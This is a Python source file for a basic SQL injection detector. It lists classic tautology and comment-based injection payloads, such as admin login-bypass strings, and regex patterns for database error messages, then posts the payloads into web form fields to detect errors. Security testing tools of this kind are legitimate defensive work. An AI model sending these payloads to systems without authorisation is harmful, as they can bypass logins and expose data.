"""SQL Injection Detector"""

import random
import re
from typing import List


PAYLOADS = [
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' #",
    "' OR '1'='1'/*",
    "' OR 1=1--",
    "' OR 1=1#",
    "' OR 1=1/*",
    '") OR "1"="1',
    "') OR '1'='1",
    "1' AND '1'='1",
    "1\" AND \"1\"=\"1",
    "admin' --",
    "admin' #",
    "admin'/*",
    "' or 1=1--",
    "' or '1'='1'--",
    "') or ('1'='1'",
    "1' AND '1'='1",
    "1 AND 1=1",
    "1 AND 1=1--",
]

ERROR_PATTERNS = [
    r"SQL syntax.*MySQL",
    r"Warning.*mysql_",
    r"MySQLSyntaxErrorException",
    r"valid MySQL result",
    r"PostgreSQL.*ERROR",
    r"Warning.*pg_",
    r"valid PostgreSQL result",
    r"Npgsql\.",
    r"SQLServer JDBC",
    r"Microsoft SQL Native Client error",
    r"ODBC SQL Server",
    r"SQLite/JDBCDriver",
    r"System.Data.SQLite.SQLiteException",
]


class SQLiDetector:
    def __init__(self):
        self.payloads = PAYLOADS
        self.error_patterns = [re.compile(p, re.IGNORECASE) for p in ERROR_PATTERNS]

    def _check_error(self, response: str) -> bool:
        for pattern in self.error_patterns:
            if pattern.search(response):
                return True
        return False

    def _check_boolean(self, original_response: str, test_response: str) -> bool:
        if abs(len(original_response) - len(test_response)) > 100:
            return True
        if "true" in original_response.lower() and "true" not in test_response.lower():
            return True
        if "false" in original_response.lower() and "false" not in test_response.lower():
            return True
        return False

    def detect(self, url: str, form: dict) -> List[dict]:
        vulnerabilities = []
        
        if form.get("method") != "post":
            return vulnerabilities
        
        import requests
        
        for payload in self.payloads[:5]:
            try:
                data = {}
                for inp in form.get("inputs", []):
                    if inp.get("type") in ["text", "email", "password", "search"]:
                        data[inp["name"]] = payload
                    elif inp.get("type") == "hidden":
                        data[inp["name"]] = inp.get("value", "")
                    elif not inp.get("type") or inp.get("type") == "text":
                        data[inp["name"]] = payload
                
                if not data:
                    continue
                
                action = form.get("action", url)
                response = requests.post(action, data=data, timeout=5)
                
                if self._check_error(response.text):
                    vulnerabilities.append({
                        "type": "SQL Injection",
                        "severity": "critical",
                        "description": f"SQL error detected with payload: {payload}",
                    })
                    break
                    
            except requests.RequestException:
                continue
        
        return vulnerabilities